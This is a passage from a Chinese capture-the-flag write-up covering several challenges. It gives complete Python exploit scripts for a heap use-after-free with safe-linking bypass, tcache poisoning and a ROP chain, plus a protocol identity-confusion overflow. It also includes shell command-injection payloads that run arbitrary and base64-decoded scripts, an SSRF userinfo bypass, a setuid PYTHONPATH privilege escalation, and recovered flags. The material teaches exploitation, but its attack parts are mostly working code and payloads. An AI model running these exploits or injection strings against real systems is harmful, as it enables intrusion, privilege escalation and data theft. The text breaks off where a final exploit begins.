服务的核心对象是维修任务 job。任务结构保存数据指针、长度、容量和状态字段。不同请求长度会进入三种固定容量：

| 请求长度 | malloc 大小 | chunk 大小 |
| --- | --- | --- |
| 8～144 | `0x90` | `0xa0` |
| 145～288 | `0x120` | `0x130` |
| 289～1280 | `0x500` | `0x510` |

需要组合利用的接口如下：

- `cancel` 会释放任务的数据指针并清除 active 标记，但不会清空指针和 exists 标记，产生 UAF。
- `receipt` 不检查 active，会把任务指针所指位置的第一个八字节作为 `record_tag` 返回。
- `revision` 对已存在任务写入恰好三个可控字节，同样不检查 active。
- `evidence` 能向 active 任务指向的缓冲区复制可控内容。
- snapshot 使用 `malloc(0x90)`，对象偏移 `0x10` 保存一个指针。查询 snapshot 时会解引用该指针，并把结果作为 `trace_tag` 返回。

#### 权限绕过

`/cgi-bin/config-backup.bin` 未经认证即可访问，其中直接保存管理员用户名和密码。使用该凭据登录后可获得 SID。

`/api/service/dispatch` 返回 AES-CBC 加密的 review envelope。明文中包含 `BL855|role=0|v1!`，但没有完整性校验。CBC 模式中修改前一密文块会按位翻转后一明文块，因此将 envelope 的第 27 字节异或 `1`，可以把角色从 `role=0` 改为 `role=1`。提交修改后的 envelope 即可使用任务管理接口。

#### 泄露 PIE 与构造任意读

先创建两个短任务 A、B，依次释放后读取 freed chunk 的首八字节。glibc safe-linking 使用：

```
encoded_next = next ^ (chunk_address >> 12)
```

空链表节点可泄露页号，另一个节点可泄露编码后的 next。枚举页内按 `0x10` 对齐的偏移即可精确恢复 A 的地址，代码同时处理两个相邻 chunk 跨页的情况。

随后创建两个 snapshot，它们依次取走 B 和 A。旧任务 A 仍指向现已变成 snapshot 的 chunk，调用 `receipt(A)` 会泄露 snapshot 回调函数地址。减去函数偏移 `0x5270` 得到 PIE 基址。

再创建并释放两个短任务 C、D，通过 `revision(D)` 修改 D 的 safe-linked next 的低三个字节，使其指向 snapshot A。两次同尺寸分配后，第二个 active job 与 snapshot A 重叠。通过这个 job 的 `evidence` 修改 snapshot 偏移 `0x10` 的指针，再查询 snapshot，就得到任意地址八字节读取原语。

#### 泄露 libc 与栈地址

创建一个 300 字节任务和一个相邻 guard。对应的 `0x510` chunk 释放后进入 unsorted bin，`receipt` 泄露 main arena 指针。泄露值减去 `0x1d3cc0` 得到 libc 基址。

任意读访问 `libc + 0x1db320` 的 `environ` 得到栈地址。通常 main 的保存返回地址位于 `environ - 0x120`；Exp 会先验证该候选位置是否同时满足 `libc + 0x2724a` 和相邻的 `PIE + 0x2340` 特征，验证失败则向下扫描栈。找到保存返回地址后，根据 main 的固定栈帧大小 `0x37e8` 计算最终 tcache 目标：

```
main_rsp    = saved_main_return - 0x37e8
stack_target = main_rsp - 0x10
```

#### tcache 定向到栈

最终阶段使用 `0x130` 大小的 medium chunk：

1. 释放两个 medium chunk，恢复第一个 chunk 的真实地址。
2. 重新分配，使其中一个 chunk 成为 active job 的缓冲区。
3. 再释放一对 medium chunk，通过三字节写把链表 next 指向这个 active chunk。
4. 两次分配后得到两个 job 指向同一个 chunk，形成 active 别名。
5. 释放一个 filler，再释放其中一个别名，使 tcache 链成为 `victim -> filler`。
6. 通过仍然 active 的另一个别名完整覆盖 victim 的 safe-linked next，将其编码为栈目标地址。
7. 第一次 malloc 取出 victim，第二次 malloc 返回栈地址，随请求体复制的 ROP 链覆盖返回地址。

目标检查只拒绝落在 PIE 映射范围内的 malloc 返回值，栈地址可以通过检查。

#### ORW

利用 snapshot 重叠 chunk 的空闲区域保存字符串 `/flag`。ROP 依次调用 `open`、`read`、`write`；`open` 的返回值通过 `xchg edi, eax; ret` 转入 `read` 的文件描述符参数，读取结果写入 PIE 的可写区域，再通过 HTTP 连接文件描述符 6 返回。

关键 libc 偏移如下：

| 符号或 gadget | 偏移 |
| --- | --- |
| `pop rdi; ret` | `0x277e5` |
| `pop rsi; ret` | `0x28f99` |
| `pop rdx; ret` | `0xfdf0d` |
| `ret` | `0x26e99` |
| `xchg edi, eax; ret` | `0x141dcc` |
| `open` | `0xf7fc0` |
| `read` | `0xf82a0` |
| `write` | `0xf8340` |
| `environ` | `0x1db320` |

最终得到：

```
flag{pm7N9VrAOKIxxQpwQisbrbU1lR0GAQ221GpyxmN4}
```

#### Exp

```python
#!/usr/bin/env python3
import argparse
import http.client
import json
import os
import re
import struct
import time
import urllib.parse

def p64(value):
    return struct.pack("<Q", value)

def recover_first(mask, encoded_next, chunk_size):
    page = mask << 12
    matches = []
    for low in range(0, 0x1000, 0x10):
        first = page + low
        second = first + chunk_size
        if first ^ (second >> 12) == encoded_next:
            matches.append(first)
    if len(matches) != 1:
        raise RuntimeError(f"safe-linking recovery failed: {matches!r}")
    return matches[0]

class Client:
    def __init__(self, host, port, timeout, proxy=""):
        self.host = host
        self.port = port
        self.timeout = timeout
        self.sid = None
        self.proxy = None
        if proxy:
            if "://" not in proxy:
                proxy = "http://" + proxy
            parsed = urllib.parse.urlparse(proxy)
            if parsed.scheme != "http" or not parsed.hostname:
                raise ValueError("--proxy must be an HTTP proxy, e.g. http://127.0.0.1:7897")
            self.proxy = (parsed.hostname, parsed.port or 80)

    def req(self, method, path, body=b"", content_type=None):
        if isinstance(body, str):
            body = body.encode()
        headers = {}
        if self.sid:
            headers["Cookie"] = f"SID={self.sid}"
        if content_type:
            headers["Content-Type"] = content_type

        if self.proxy:
            connection = http.client.HTTPConnection(*self.proxy, timeout=self.timeout)
            target = f"http://{self.host}:{self.port}{path}"
            headers["Host"] = f"{self.host}:{self.port}"
        else:
            connection = http.client.HTTPConnection(self.host, self.port, timeout=self.timeout)
            target = path

        try:
            connection.request(method, target, body=body, headers=headers)
            response = connection.getresponse()
            data = response.read()
            status = response.status
            cookie = response.getheader("Set-Cookie")
        finally:
            connection.close()

        if cookie:
            match = re.search(r"SID=([0-9a-f]{32})", cookie)
            if match:
                self.sid = match.group(1)

        try:
            value = json.loads(data or b"{}")
        except (json.JSONDecodeError, UnicodeDecodeError):
            value = data
        if status != 200:
            preview = data[:160] if isinstance(data, bytes) else value
            raise RuntimeError(f"{method} {path}: HTTP {status}: {preview!r}")
        return value

    def req_retry(self, method, path, body=b"", content_type=None, attempts=30, delay=2.0):
        last_error = None
        for attempt in range(1, attempts + 1):
            try:
                return self.req(method, path, body, content_type)
            except Exception as error:
                text = str(error)
                transient = (
                    isinstance(error, (OSError, http.client.HTTPException))
                    or "HTTP 502" in text
                    or "HTTP 503" in text
                    or "HTTP 504" in text
                )
                if not transient or attempt == attempts:
                    raise
                last_error = error
                print(
                    f"[-] transient failure on {method} {path} "
                    f"({attempt}/{attempts}): {error}",
                    flush=True,
                )
                time.sleep(delay)
        raise RuntimeError(last_error)

    def setup(self, backup, attempts=30, delay=2.0):
        config = dict(line.split(b"=", 1) for line in backup.splitlines() if b"=" in line)
        form = urllib.parse.urlencode({
            "username": config[b"admin_user"].decode(),
            "password": config[b"admin_password"].decode(),
        })
        self.req_retry(
            "POST",
            "/api/login",
            form,
            "application/x-www-form-urlencoded",
            attempts,
            delay,
        )

        dispatch = self.req_retry(
            "GET", "/api/service/dispatch", attempts=attempts, delay=delay
        )
        envelope = bytearray.fromhex(dispatch["review_envelope"])
        envelope[27] ^= 1
        self.req_retry(
            "POST",
            "/api/service/dispatch",
            envelope.hex(),
            "text/plain",
            attempts,
            delay,
        )

    def create(self, data):
        return self.req("POST", "/api/service/jobs", data, "application/octet-stream")["id"]

    def cancel(self, job_id):
        self.req("POST", f"/api/service/jobs/{job_id}/cancel")

    def receipt(self, job_id):
        value = self.req("GET", f"/api/service/jobs/{job_id}/receipt")
        return int(value["record_tag"], 16)

    def revision(self, job_id, data):
        if len(data) != 3:
            raise ValueError("revision primitive requires exactly three bytes")
        self.req(
            "POST",
            f"/api/service/jobs/{job_id}/revision",
            data,
            "application/octet-stream",
        )

    def evidence(self, job_id, data):
        self.req(
            "POST",
            f"/api/service/jobs/{job_id}/evidence",
            data,
            "application/octet-stream",
        )

def wait_ready(client, attempts, delay):
    last_error = None
    for attempt in range(1, attempts + 1):
        try:
            backup = client.req("GET", "/cgi-bin/config-backup.bin")
            if not isinstance(backup, bytes) or b"admin_user=" not in backup:
                raise RuntimeError("configuration backup validation failed")
            print(f"[+] backend is ready (probe {attempt})", flush=True)
            return backup
        except Exception as error:
            last_error = error
            print(f"[-] probe {attempt}/{attempts}: {error}", flush=True)
            if attempt != attempts:
                time.sleep(delay)
    raise RuntimeError(f"target did not become ready: {last_error}")

def exploit(client, backup, setup_attempts, setup_delay):
    client.setup(backup, setup_attempts, setup_delay)
    print("[+] authenticated and review role enabled", flush=True)

    a = client.create(b"A" * 16)
    b = client.create(b"B" * 16)
    client.cancel(a)
    mask_a = client.receipt(a)
    client.cancel(b)
    encoded_a = client.receipt(b)
    address_a = recover_first(mask_a, encoded_a, 0xA0)

    client.req("POST", "/api/service/snapshots")
    client.req("POST", "/api/service/snapshots")
    pie = client.receipt(a) - 0x5270
    print(f"[+] PIE  = {pie:#x}", flush=True)

    c = client.create(b"C" * 16)
    d = client.create(b"D" * 16)
    client.cancel(c)
    mask_c = client.receipt(c)
    client.cancel(d)
    client.receipt(d)
    client.revision(d, p64(address_a ^ mask_c)[:3])

    client.create(b"X" * 16)
    fake = bytearray(64)
    fake[0:8] = p64(0x1122334455667788)
    fake[16:24] = p64(address_a)
    fake[24:29] = b"FAKE\0"
    overlap = client.create(fake)

    victim = client.create(b"V" * 300)
    client.create(b"G" * 300)
    client.cancel(victim)
    libc = client.receipt(victim) - 0x1D3CC0
    print(f"[+] libc = {libc:#x}", flush=True)

    def read64(address):
        probe = bytearray(64)
        probe[16:24] = p64(address)
        probe[24:29] = b"READ\0"
        client.evidence(overlap, probe)
        value = client.req("GET", "/api/service/snapshots")
        return int(value["trace_tag"], 16)

    stack = read64(libc + 0x1DB320)
    expected_libc_return = libc + 0x2724A
    expected_pie_value = pie + 0x2340

    candidate = stack - 0x120
    if (
        read64(candidate) == expected_libc_return
        and read64(candidate + 0x10) == expected_pie_value
    ):
        saved_main_return = candidate
    else:
        saved_main_return = None
        for address in range(stack - 0x500, stack, 8):
            if read64(address) != expected_libc_return:
                continue
            if read64(address + 0x10) == expected_pie_value:
                saved_main_return = address
                break
        if saved_main_return is None:
            raise RuntimeError("main stack frame was not found")

    main_rsp = saved_main_return - 0x37E8
    stack_target = main_rsp - 0x10
    print(f"[+] stack target = {stack_target:#x}", flush=True)

    path_holder = bytearray(80)
    path_holder[16:24] = p64(address_a)
    path_holder[24:29] = b"HOLD\0"
    path_holder[64:70] = b"/flag\0"
    client.evidence(overlap, path_holder)

    ma = client.create(b"a" * 288)
    mb = client.create(b"b" * 288)
    client.cancel(ma)
    mask_ma = client.receipt(ma)
    client.cancel(mb)
    encoded_ma = client.receipt(mb)
    address_ma = recover_first(mask_ma, encoded_ma, 0x130)

    client.create(b"x" * 288)
    active_alias = client.create(b"v" * 288)

    mc = client.create(b"c" * 288)
    md = client.create(b"d" * 288)
    client.cancel(mc)
    mask_mc = client.receipt(mc)
    client.cancel(md)
    client.receipt(md)
    address_mc = recover_first(mask_mc, client.receipt(md), 0x130)
    address_md = address_mc + 0x130
    encoded_victim = address_ma ^ (address_md >> 12)
    client.revision(md, p64(encoded_victim)[:3])

    client.create(b"p" * 288)
    alias = client.create(b"q" * 288)
    filler = client.create(b"f" * 288)
    client.cancel(filler)
    client.cancel(alias)

    encoded_stack = stack_target ^ (address_ma >> 12)
    client.evidence(active_alias, p64(encoded_stack))
    client.create(b"z" * 288)

    pop_rdi = libc + 0x277E5
    pop_rsi = libc + 0x28F99
    pop_rdx = libc + 0xFDF0D
    ret = libc + 0x26E99
    xchg_edi_eax = libc + 0x141DCC
    libc_open = libc + 0xF7FC0
    libc_read = libc + 0xF82A0
    libc_write = libc + 0xF8340
    scratch = pie + 0x23000
    flag_path = address_a + 64

    chain = [
        0xDEADBEEFDEADBEEF,
        pop_rdi, 6,
        pop_rsi, flag_path,
        pop_rdx, 8,
        ret, libc_write,
        pop_rdi, flag_path,
        pop_rsi, 0,
        ret, libc_open,
        xchg_edi_eax,
        pop_rsi, scratch,
        pop_rdx, 0x100,
        libc_read,
        pop_rdi, 6,
        pop_rsi, scratch,
        pop_rdx, 0x100,
        ret, libc_write,
        0,
    ]
    rop = b"".join(p64(value) for value in chain).ljust(288, b"\0")
    result = client.req("POST", "/api/service/jobs", rop, "application/octet-stream")
    if not isinstance(result, bytes):
        result = json.dumps(result).encode()

    match = re.search(rb"[A-Za-z0-9_]{2,32}\{[^}\r\n]{1,256}\}", result)
    if not match:
        raise RuntimeError(f"ROP completed but no flag was found: {result[:300]!r}")
    return match.group(0).decode(errors="replace")

def parse_args():
    parser = argparse.ArgumentParser(description="Pending Review exploit")
    parser.add_argument("host", nargs="?", default="47.76.163.18")
    parser.add_argument("port", nargs="?", type=int, default=18080)
    parser.add_argument("--timeout", type=float, default=30.0)
    parser.add_argument(
        "--proxy",
        default=os.environ.get("HTTP_PROXY", ""),
        help="HTTP proxy; defaults to HTTP_PROXY",
    )
    parser.add_argument("--direct", action="store_true", help="ignore HTTP_PROXY")
    parser.add_argument("--wait-attempts", type=int, default=30)
    parser.add_argument("--wait-delay", type=float, default=2.0)
    return parser.parse_args()

def main():
    args = parse_args()
    proxy = "" if args.direct else args.proxy
    client = Client(args.host, args.port, args.timeout, proxy)
    backup = wait_ready(client, args.wait_attempts, args.wait_delay)
    flag = exploit(client, backup, args.wait_attempts, args.wait_delay)
    print(f"[FLAG] {flag}")

if __name__ == "__main__":
    main()
```

---

### 16. Handoff

#### 协议恢复

消息认证码使用 HMAC-SHA256，每个字段按四字节大端长度加字段内容编码。
完整认证流程为：

```
REGISTER -> CHAL -> AUTH -> OPEN -> ACCESS
```

各标签依次为 `CHL`、`ATH`、`IAS`、`RTY`、`RNW`、`CLS`。身份断言绑定
`id`、`ns`、`exp`；RENEW 计数器从 1 开始，note 最长 8 字节。

#### RETRY 身份语义裂缝

RETRY 校验时使用会话原展示身份及其长期密钥重建 MAC，但校验成功后直接把
请求中的 `id` 写入展示身份。设原身份为 `A`，构造如下：

```
request.id = ops
rtag = HMAC(K_A, LP("RTY", A, sid))
```

会话的展示身份变成 `ops`，认证断言绑定身份仍为 `A`。MIGRATE 门控只检查
展示身份，因此可以用普通注册用户进入迁移通道。

#### migd 内存漏洞

通过 hist 的负偏移读取恢复出迁移记录与 migd 代码。每条记录的关键布局为：

```
+0x08  identity[16]
+0x18  assertion[64]
+0x58  raw_history
+0x60  compact_view
+0x68  history_count
+0x6c  committed
```

export 为原始历史分配 `count * 16` 字节，却只为紧凑视图分配
`min(count, 16) * 16` 字节。hist 每次都会把全部历史整理到紧凑视图：先写入
`count` 个八字节时钟，再写入 `count` 个八字节 note。

令 `count=19`，紧凑视图只分配 `0x100` 字节，hist 实际写入 `0x130`
字节。连续 export 消耗对应 tcache 后，紧凑视图与 `0x90` 大小的迁移记录相邻。
note 使用以下布局：

```
note[13] = 0                         # 下一块 prev_size
note[14] = p64(0x91)                 # 下一块 size
note[15] = 0                         # 记录编号与状态
note[16] = b"flagadmi"
note[17] = b"n\0\0\0\0\0\0\0"
note[18] = 0
```

hist 后，记录的 `identity[16]` 变为 `flagadmin`。commit 直接把记录身份回填到
会话，不重新验证身份断言，随后 `ACCESS(sid, flagadmin)` 返回受保护资源。

#### Exp

```python
#!/usr/bin/env python3
import hashlib
import hmac
import json
import secrets
import socket
import ssl
import struct
import sys
import time

def lp(*fields):
    result = bytearray()
    for field in fields:
        if isinstance(field, int):
            field = str(field)
        if isinstance(field, str):
            field = field.encode()
        result += struct.pack(">I", len(field)) + field
    return bytes(result)

def mac(key_hex, *fields):
    return hmac.new(bytes.fromhex(key_hex), lp(*fields), hashlib.sha256).hexdigest()

class Client:
    def __init__(self, host, port):
        raw = socket.create_connection((host, port), timeout=10)
        raw.settimeout(15)
        if host.endswith(".cyberpeace.cn"):
            raw = ssl._create_unverified_context().wrap_socket(raw, server_hostname=host)
            raw.settimeout(15)
        self.sock = raw
        self.io = raw.makefile("rwb", buffering=0)

    def request(self, message):
        wire = json.dumps(message, separators=(",", ":")).encode() + b"\n"
        self.io.write(wire)
        line = self.io.readline()
        if not line:
            raise RuntimeError("connection closed")
        response = json.loads(line)
        if not response.get("ok"):
            raise RuntimeError(response)
        return response

def exploit(host, port):
    client = Client(host, port)
    identity = "x" + secrets.token_hex(3)
    sid = "s" + secrets.token_hex(5)

    registered = client.request({"op": "REGISTER", "id": identity})
    challenge = client.request({"op": "CHAL", "id": identity})
    assertion = client.request({
        "op": "AUTH",
        "id": identity,
        "ns": challenge["ns"],
        "tag": mac(registered["key"], "ATH", identity, challenge["ns"]),
    })
    client.request({
        "op": "OPEN",
        "id": identity,
        "sid": sid,
        "ns": challenge["ns"],
        "exp": assertion["exp"],
        "assertion": assertion["assertion"],
    })

    crafted_notes = {
        15: "9100000000000000",
        17: "666c616761646d69",
        18: "6e00000000000000",
    }
    for counter in range(1, 20):
        client.request({
            "op": "RENEW",
            "id": identity,
            "sid": sid,
            "rtag": mac(registered["key"], "RNW", sid, counter),
            "note_hex": crafted_notes.get(counter, "0000000000000000"),
        })

    client.request({
        "op": "RETRY",
        "id": "ops",
        "sid": sid,
        "rtag": mac(registered["key"], "RTY", identity, sid),
    })

    latest = None
    for _ in range(24):
        latest = client.request({
            "op": "MIGRATE", "sid": sid, "action": "export",
        })["record"]

    probe = client.request({
        "op": "MIGRATE", "sid": sid, "action": "hist",
        "record": latest, "off": 0x110, "len": 0x20,
    })
    leaked = bytes.fromhex(probe["data"])
    if leaked[8:17] != b"flagadmin":
        raise RuntimeError("heap layout miss")

    committed = client.request({"op": "MIGRATE", "sid": sid, "action": "commit"})
    if committed.get("identity") != "flagadmin":
        raise RuntimeError("identity overwrite failed")
    granted = client.request({"op": "ACCESS", "sid": sid, "id": "flagadmin"})
    resource = granted.get("resource", "")
    if "flag{" not in resource:
        raise RuntimeError("flag missing")
    print(resource, flush=True)
    return True

def main():
    host = sys.argv[1]
    port = int(sys.argv[2])
    for attempt in range(3):
        try:
            if exploit(host, port):
                return
        except Exception as exc:
            print(f"attempt {attempt + 1} failed: {exc}", file=sys.stderr, flush=True)
            time.sleep(1)
    raise SystemExit(1)

if __name__ == "__main__":
    main()
```

Flag：`flag{qIHGEdek1XhrOpKTWq9aBTs8tSUi1gG250DFwQMa}`

---

## Reverse

### 17. Bootleg Update

#### Bootleg Update — Write-up

> 环境：`http://<instance>.nestctf.cyberpeace.cn:58080`（题目另给内网地址，外部不可达，只能走控制台）
> 指纹：`Server: MimicIVIUpdate/74.00-lab Python/3.11.17`
> 凭据：`service.engineer@mimic-ivi.test` / `Mimic-Update-2026`
> 结果：`flag{FcUifUHkVahg4906IYjwmZYrMkGOKmtkX1XjNkNE}`

#### 0. 剧情 ↔ 事实

| 剧情 | 事实 |
| --- | --- |
| 部署“完成” | `update_engine.log` 里 VIP 走 `verification=compatibility legacy=yes`，**跳过哈希校验** |
| Secondary ECU 身份不符 | `VIP_B` 分区 sha256 = `4e56a1aa…`，省批目标是 `5f8d2f4c…` |
| 更新主机留了部署记录 | `/app/incident/` 下：eMMC 快照、两个 `.bup` 包、targets/manifest、引擎日志、AArch64 校验器 |
| 秘密藏在更新证据里 | `VIP_B` 镜像内的 **DREC 诊断记录**（加密） |

#### 1. 侦察

`GET /` 是 Vue SPA，API 全在 `/api/v1/`：`login/logout/session`、`workspace`、`vehicles`、`deployments`、`releases`、`cases`、`audit`、`PATCH cases/<id>`、`GET cases/<id>/partition-map`、`POST update/scan`。

`workspace` 直接自曝扫描器策略：

```json
"scanner": {"default_path":"/app/public/sample_update.up","accepted_suffix":".up","service":"removable-media-inspector"}
```

`cases/<id>/partition-map` 下载到的 eMMC 分区表是后面所有二进制分析的说明书：

| 区域 | 范围 | 说明 |
| --- | --- | --- |
| BOOTCTRL | `0x0000–0x1000` | 0x40 字节冗余启动控制记录 |
| IVI_A / IVI_B | `0x1000–0x4000` / `0x4000–0x7000` | 主控 A/B |
| VIP_A / VIP_B | `0x7000–0x9000` / `0x9000–0xb000` | 辅助控制器 A/B（各 8192B） |
| NAV_ASSET | `0xb000–0xc000` | 导航资源 |
| VERSION_JOURNAL | `0xc000–0xd000` | 0x20 字节追加条目 |
| spare | `0xd000–0x10000` | 已擦除 |

并注明：多字节小端；BOOTCTRL 与 VERSION_JOURNAL 条目**尾部是 CRC-32/IEEE**；“实现相关元数据可能因 VIP 镜像不同”——DREC 的伏笔。

#### 2. 漏洞：介质检查器的命令注入

正常扫描返回 `exit_code` + 裸的 `unzip -l` 输出，说明后端起子进程且路径进了 shell。盲打 `;` 失败，但错误报文把整条 payload 当文件名回显，且引号被吞、`\{`→`{` 而 `\(` 保留——用本地 dash 复现 `sh -c "unzip -l '<path>'"` 与靶机**逐字节一致**，确认形态：

```python
subprocess.run(f"unzip -l '{media_path}'", shell=True)
```

绕过：自己闭合单引号，末尾用 `#` 吃掉 app 补的收尾引号（同时保住 `.up` 后缀校验）：

```python
payload = "/app/public/sample_update.up';exec 2>&1;id;ls -la /app/incident;#.up"
```

少了 `#` 会因引号不配对整行语法错误（`Unterminated quoted string`），一条命令都不会执行。

三个实战坑：**① `media_path` 上限 1024 字节**（超长报 `400 update_path_must_end_in_up`，脚本先 base64 再落地执行）；**② 扫描配额**（约 3~4 次后 `429 scan_limit`，换 token 无效）；**③ 服务是单线程 `http.server`，并发即挂**。所以每次扫描都要“一次到位”，用压缩回传：

```
payload = "/app/public/sample_update.up';exec 2>&1;echo B64|base64 -d >/tmp/e.py;python3 /tmp/e.py;#.up"
```

#### 3. 证据与真凶

`/app/incident/`：`director_targets.json`、`image_targets.json`、`vehicle_version_manifest.json`、`emmc_snapshot.bin`(64K)、`field_4.1.3.bup`、`factory_4.1.2.bup`、`update_engine.log`、`update_guard`(AArch64 ELF，x86 容器里跑不了)。

- targets 对同一目标一致：`vip/VIP-CTRL-07/vip-fw-2.8.6.bin`，`length=8192`，`sha256=5f8d2f4c…`，`custom.diagnostic_offset=640`；
- `VIP_B` 区段 sha256 = `4e56a1aa…` = 案件 `reported_sha256`；
- `field_4.1.3.bup` 里 `vip_b` 记录（relative 12544）sha256 **也是** `4e56a1aa…` → 不是设备被换，而是**部署包本身是 bootleg**；
- 省批哈希 `5f8d2f4c…` 在快照与两个包里**都不存在**（对 BUP2 做全偏移 8KB 窗口 sha256 滚动搜索，零命中）；
- 日志 `target=vip_b … verification=compatibility legacy=yes` → 兼容策略跳过校验，BUP2 记录的 `flags` legacy 位（bit0=0/bit1=1）印证。

#### 4. 读懂快照（结构 + CRC）

```python
# BOOTCTRL: 0x40 步长，crc32([0:28]) 在 +28
#  BTCT | seq(u32@+4) | slot 字母@+9 | journal head(u32@+12) | boot nonce(u32@+20)
# VERSION_JOURNAL: 0x20 步长
#  VREC | seq@+4 | 组件号@+8(=2 即 VIP) | slot@+12 | version@+16 | release@+20 | nonce@+24
# DREC: 位于 partition_start + diagnostic_offset(640)
#  "DREC" | schema:u16 | ct_len:u16 | version:u32 | nonce:u32 | crc32(明文):u32 | 密文
```

取法（关键片段）：

```python
valid = lambda raw: crc32(raw[:28]) == struct.unpack_from("<I", raw, 28)[0]
boots = [(u32(flash, o+4), o) for o in range(0, 0x1000, 0x40)
         if valid(flash[o:o+32]) and flash[o:o+4] == b"BTCT" and chr(flash[o+9]) == "B"]
boot_seq, boot_off = max(boots)                      # → seq 88, 0x40
boot_nonce = u32(flash, boot_off + 20)               # 0x5d62196e
journal_head = u32(flash, boot_off + 12)             # 5
jrecs = [(u32(flash,o+4), o) for o in range(0xC000, 0xD000, 0x20)
         if valid(flash[o:o+32]) and u32(flash,o+8) == 2 and chr(flash[o+12]) == "B"]
jseq, joff = max(jrecs)                              # → seq 5 == journal_head
jnonce, release, jver = u32(flash,joff+24), u32(flash,joff+20), u32(flash,joff+16)
```

即：**有效启动记录 = B 槽（seq 88）、journal 头 = 5、VIP 记录 = 2.8.6（release 42）**，与案件结论闭合。

#### 5. 解密 DREC

解法来源：`ctf` 用户可读的 flag 注入脚本（题目把算法留在了现场）。核心：

```python
DIAG_BOX = bytes.fromhex("819fb429ed630ad51c72c84ea638f157")

def diag_crypt(data, version, nonce, release, ecu, install_binding):
    st = (nonce ^ version ^ 0x6D2B79F5 ^ crc32(ecu.encode()) ^ rol32(release,5) ^ install_binding) & M32
    out = bytearray()
    for i, v in enumerate(data):
        lane = i & 15
        key  = rol8(DIAG_BOX[lane] ^ ((0x5D + 11*lane) & 0xFF), lane % 7)
        st ^= (st << 13) & M32; st ^= st >> 17; st ^= (st << 5) & M32
        st  = (st + key + i*0x9E37) & M32
        out.append(v ^ ((st >> ((i & 3)*8)) & 0xFF) ^ rol8(key, i & 7))
    return bytes(out)

install_binding = rol32(boot_nonce ^ jnonce ^ boot_seq ^ jseq, 11)
pt = diag_crypt(ciphertext, dver, dnonce, release, "VIP-CTRL-07", install_binding)
```

参数全部来自快照自身：`drec_version == jver == 0x00020806`、`drec_nonce = 0xc0dec0de`（= manifest 里 VIP 的 `nonce`）、`release = 42`、`ecu_serial = VIP-CTRL-07`。

#### 6. 结果与校验

```
VIP_A -> VIP_DIAG|ecu=aux-ctrl|slot=A|result=CLEAN|token=retired_slot_only|end
VIP_B -> VIP_DIAG|ecu=aux-ctrl|slot=B|result=AUTH_GAP|flag{...}|end
```

三重独立校验：① 明文 `crc32` == DREC 头里存的 `crc32(明文)`（`0xcbd882e3`）；② `sha256("bootleg-install-binding\0"+flag)` 前 8 字节 = `0x5d62196e 0x979a0366`，正好等于快照回写的两个 nonce（**与 flag 强绑定**）；③ A 槽解出 `result=CLEAN / retired_slot_only` 诱饵，印证只有 B 被动过。

#### FLAG

```
flag{FcUifUHkVahg4906IYjwmZYrMkGOKmtkX1XjNkNE}
```

---

### 18. Wasmnesia

#### 信息收集与正式制品

使用题目给出的账号登录后，前端会读取插件部署、生产运行、数据源和支持制品。目标运行是 `job-f1234001`，当前插件为 `ledger-shift@3.7.1`，生产主机为 `linux/aarch64`。支持制品中有一个 ARM64 ELF：`edge_context_diag_aarch64`。

数据源连接诊断会请求 `http://preview.reports.local/catalog/roadrunner-q3`，返回正式导出的缓存信息：

```
authority=127.0.0.1:9090
artifact_path=/internal/v1/artifacts/runs/job-f1234001/formal.wexp
```

连接器先检查原始字符串是否以 `http://preview.reports.local` 开头，随后才用标准 URL 解析器确定真实主机。因此可以把允许的域名放进 userinfo：

```
http://preview.reports.local@127.0.0.1:9090/internal/v1/artifacts/runs/job-f1234001/formal.wexp
```

原始字符串通过前缀检查，解析后的 `hostname` 是允许访问的 `127.0.0.1`，最终取得 `formal.wexp`。

#### WEXP、WASM 与 ARM64 上下文

WEXP 使用 80 字节头部：

```
0x00  magic = WEXP
0x04  version = 2
0x06  block_size = 64
0x08  block_count = 17
0x0c  job_id
0x10  tenant_tag
0x14  plugin_rev
0x18  batch_base
0x1c  flags = 3
0x20  插件 SHA-256 前 16 字节
0x30  ARM64 主机 SHA-256 前 16 字节
0x40  原始 EdgeIPC SHA-256 前 16 字节
0x50  17 个加密块
```

WASM 只有三个函数。`mix32` 的完整逻辑为：

```
x = x + lane * 0x9e3779b9
x ^= rol32(x, 13)
x *= 0x85ebca6b
x ^= x >> 16
x = rol32(x, 7) + 0xc2b2ae35
```

`derive_seed` 读取六个 32 位上下文字段：

```
seed = mix32(
    low
    ^ rol32(high, 11)
    ^ rol32(job_id, 3)
    ^ tenant_tag * 0x27d4eb2d
    ^ 0x5741534d,
    plugin_rev
)
```

`transform_batch` 根据种子生成块步长、起始块和块内旋转：

```
stride = (mix32(seed, 0) & 15) + 1
first  = mix32(seed, 1) % block_count
rotate = mix32(seed, 2) & 63
```

第 `i` 个输出块的第 `j` 个字节为：

```
source_block  = (i * stride + first) % block_count
source_offset = (j * 13 + rotate) & 63
output[i][j]  = input[source_block][source_offset]
                ^ (mix32(seed, i * 64 + j) & 0xff)
```

逐项反填即可逆转，不需要爆破。

浏览器预览只计算 `low`，并把 `high` 写成 0。ARM64 诊断程序中的上下文构造函数同时返回两个 32 位字：

```
low = rol32((job_id * 0x045d9f3b + tenant_tag) ^ 0xa17c9e2d, plugin_rev)

high = plugin_rev * 0x9e3779b1
       ^ rol32(tenant_tag, 7)
       ^ (batch_base - job_id) * 0x1f123bb5
high += 0x6d2b79f5
```

本次运行得到：

```
low          = 0x27320a09
high         = 0x68998b27
derived_seed = 0x3db00f2d
```

用这组 ARM64 上下文逆转后得到 `EIPC` 魔数，恢复结果的 SHA-256 前 16 字节也与 WEXP 头部完全一致。浏览器上下文得到的种子为 `0xaea26e3f`，无法恢复正式制品。

#### EdgeIPC 与红驱接口

EdgeIPC 头部给出时间戳表、等级表、字符串偏移表和字符串区的位置。解析 12 条记录后得到关键数据：

```
redrive_endpoint=/api/v1/operations/redrives
execution_id=job-f1234001 generation=6
input_sha256=a8005c06ae4acb79365538573a5269b802273166571b64dffeb807a512564e4a
profile=archive-jsonl processor=edge-post
health_attestation=edge-health/2
```

红驱接口校验执行编号、代数和输入摘要，随后构造命令：

```
/usr/local/bin/edge-post --input <临时文件> --profile <profile>
```

`profile` 未经过 shell 转义，分号可以追加命令。进一步检查 `edge-health` 可执行文件发现它带有 setuid root 位，执行流程为：

```
setgid(0)
setuid(0)
chdir("/app/workspace")
setenv("PYTHONPATH", "/app/workspace:/opt/edge", 1)
execl("/usr/bin/python3", "python3", "-c",
      "import edge_health; edge_health.run()", NULL)
```

`/app/workspace` 对低权限用户可写，并且排在 `PYTHONPATH` 首位。通过命令注入写入同名 `edge_health.py`，定义 `run()` 读取 `/root/flag`，再调用 setuid 包装器即可取得 flag。执行结束后删除临时模块。

#### Exp

```python
#!/usr/bin/env python3
from __future__ import annotations

import argparse
